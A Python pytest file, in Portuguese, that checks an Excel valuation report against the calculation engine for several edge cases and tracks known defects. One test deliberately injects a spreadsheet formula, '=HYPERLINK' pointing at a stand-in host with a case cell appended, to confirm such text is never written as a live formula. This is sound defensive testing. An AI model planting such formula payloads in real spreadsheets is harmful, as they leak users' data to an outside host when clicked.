"""QA do sprint 2: memória de cálculo em Excel (S2-04) em casos de borda, recalculada no LibreOffice.

Variantes do sintético: unitário adotado preenchido, lote vago, fatores neutralizados, amostras com
usar = false, amostras iguais (desvio zero), uma amostra só, profundidade no limite
exato. Defeitos QA-028, QA-029 e QA-032.
"""

from __future__ import annotations

import json
import shutil
import subprocess
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from openpyxl import load_workbook

from avaliacao.calculo import avaliar
from avaliacao.memoria import gerar
from avaliacao.modelos import Caso

from .conftest import RAIZ
from .test_memoria import valor_do_motor

S1 = RAIZ / "casos/exemplos/sintetico-01.json"
S2 = RAIZ / "casos/exemplos/sintetico-02.json"
SOFFICE = shutil.which("soffice")
Dados = dict[str, Any]


def _d(arquivo: Path) -> Dados:
    return json.loads(arquivo.read_text(encoding="utf-8"))


def _adotado(d: Dados) -> None:
    d["unitario_adotado_terreno"] = 1200.0
    d["unitario_adotado_imovel"] = 3400.0


def _lote_vago(d: Dados) -> None:
    for chave in ("amostras_imovel", "cub", "unitario_adotado_imovel"):
        d.pop(chave, None)
    for chave in ("area_construida", "padrao", "idade_aparente", "estado"):
        d["avaliando"].pop(chave)


def _neutralizados(d: Dados) -> None:
    d["amostras_terreno"][1].pop("testada")
    d["amostras_terreno"][2].pop("esquina")
    d["amostras_imovel"][0].pop("estado")
    d["amostras_imovel"][1].pop("padrao")
    d["avaliando"].pop("indice_local")


def _usar_false(d: Dados) -> None:
    d["amostras_terreno"][0]["usar"] = False
    d["amostras_imovel"][2]["usar"] = False


def _iguais(d: Dados) -> None:
    for a in d["amostras_terreno"]:
        a.update(preco=500000, area=500, testada=20, topografia="plano", esquina=True, indice_local=300,
                 natureza="transacao")  # fmt: skip


def _um_terreno(d: Dados) -> None:
    d["amostras_terreno"] = d["amostras_terreno"][:1]


def _prof_no_limite(d: Dados) -> None:
    d["avaliando"]["area_terreno"] = 18.7 * 25


def _dois_terrenos(d: Dados) -> None:
    d["amostras_terreno"] = d["amostras_terreno"][:2]


def _duas_casas(d: Dados) -> None:
    d["amostras_imovel"] = d["amostras_imovel"][:2]


VARIANTES: dict[str, tuple[Path, Callable[[Dados], None]]] = {
    "unitario-adotado": (S1, _adotado),
    "lote-vago": (S1, _lote_vago),
    "fatores-neutralizados": (S1, _neutralizados),
    "usar-false": (S1, _usar_false),
    "amostras-iguais": (S1, _iguais),
    "uma-amostra": (S1, _um_terreno),
    "profundidade-no-limite": (S2, _prof_no_limite),
}


def _divergencias(nome: str, arquivo: Path, mutar: Callable[[Dados], None], pasta: Path) -> list[str]:
    d = _d(arquivo)
    mutar(d)
    caso = Caso.model_validate(d)
    res = avaliar(caso)
    wb, mapa = gerar(caso, res)
    origem = pasta / f"{nome}.xlsx"
    wb.save(origem)
    assert SOFFICE is not None
    subprocess.run(
        [SOFFICE, f"-env:UserInstallation={(pasta / 'perfil').as_uri()}", "--headless", "--calc",
         "--convert-to", "xlsx", "--outdir", str(pasta / "rec"), str(origem)],
        check=True, capture_output=True, timeout=180,
    )  # fmt: skip
    rec = load_workbook(pasta / "rec" / origem.name, data_only=True)
    erros: list[str] = []
    for chave, (aba, cel) in sorted(mapa.items()):
        lido, esperado = rec[aba][cel].value, valor_do_motor(caso, res, chave)
        if esperado is None:
            ok = lido in (None, "")
        elif isinstance(esperado, bool | str):
            ok = lido == esperado
        else:
            assert isinstance(esperado, int | float)
            ok = isinstance(lido, int | float) and lido == pytest.approx(esperado, rel=1e-9, abs=1e-12)
        if not ok:
            erros.append(f"{chave}: planilha {lido!r} x motor {esperado!r}")
    for ws in rec.worksheets:
        for linha in ws.iter_rows():
            for c in linha:
                if isinstance(c.value, str) and c.value.startswith(("#", "Err:")):
                    erros.append(f"{ws.title}!{c.coordinate}: {c.value}")
    return erros


lo = pytest.mark.skipif(SOFFICE is None, reason="LibreOffice (soffice) não instalado")


@lo
@pytest.mark.parametrize("nome", list(VARIANTES))
def test_memoria_de_borda_recalculada_confere_com_o_motor(nome: str, tmp_path: Path) -> None:
    arquivo, mutar = VARIANTES[nome]
    assert _divergencias(nome, arquivo, mutar, tmp_path) == []


@lo
@pytest.mark.xfail(strict=True, reason="QA-028")
def test_memoria_com_metodo_insuficiente_nao_da_grau_de_precisao(tmp_path: Path) -> None:
    """Dois terrenos: o motor dá 'sem grau' (n < 3); a planilha calcula a amplitude e mostra 'III'."""
    assert _divergencias("dois-terrenos", S1, _dois_terrenos, tmp_path) == []


@lo
@pytest.mark.xfail(strict=True, reason="QA-029")
def test_memoria_sem_divergencia_quando_o_comparativo_e_insuficiente(tmp_path: Path) -> None:
    """Duas casas: o motor adota o evolutivo e não calcula divergência; a planilha mostra +15,9%."""
    assert _divergencias("duas-casas", S1, _duas_casas, tmp_path) == []


@pytest.mark.xfail(strict=True, reason="QA-032")
@pytest.mark.parametrize(
    "campo",
    ["fonte da amostra", "id da amostra", "descrição da base municipal", "via da frente"],
)
def test_texto_do_caso_nunca_vira_formula_na_memoria(campo: str) -> None:
    """Texto que começa com '=' vindo do caso (ou do CSV de captura) é gravado como fórmula: uma fonte
    '=HYPERLINK("https://…?x="&Caso!B5)' leva o hash do caso para fora ao ser clicada."""
    injetado = '=HYPERLINK("https://exemplo.invalido/?x="&Caso!B5,"ver")'
    d = _d(S2)
    if campo == "fonte da amostra":
        d["amostras_terreno"][0]["fonte"] = injetado
    elif campo == "id da amostra":
        d["amostras_terreno"][0]["id"] = "=1+1"
    elif campo == "descrição da base municipal":
        d["bases_municipais"] = [{"descricao": "=1+1", "valor": 900000}]
    else:
        d["avaliando"]["geometria"]["frentes"][0]["via"] = "=1+1"
    caso = Caso.model_validate(d)
    wb, _ = gerar(caso, avaliar(caso))
    formulas = {
        c.value
        for ws in wb.worksheets
        for linha in ws.iter_rows()
        for c in linha
        if c.data_type == "f" and isinstance(c.value, str)
    }
    assert not {f for f in formulas if f == "=1+1" or f.startswith("=HYPERLINK") or f.startswith("=1+1 ")}
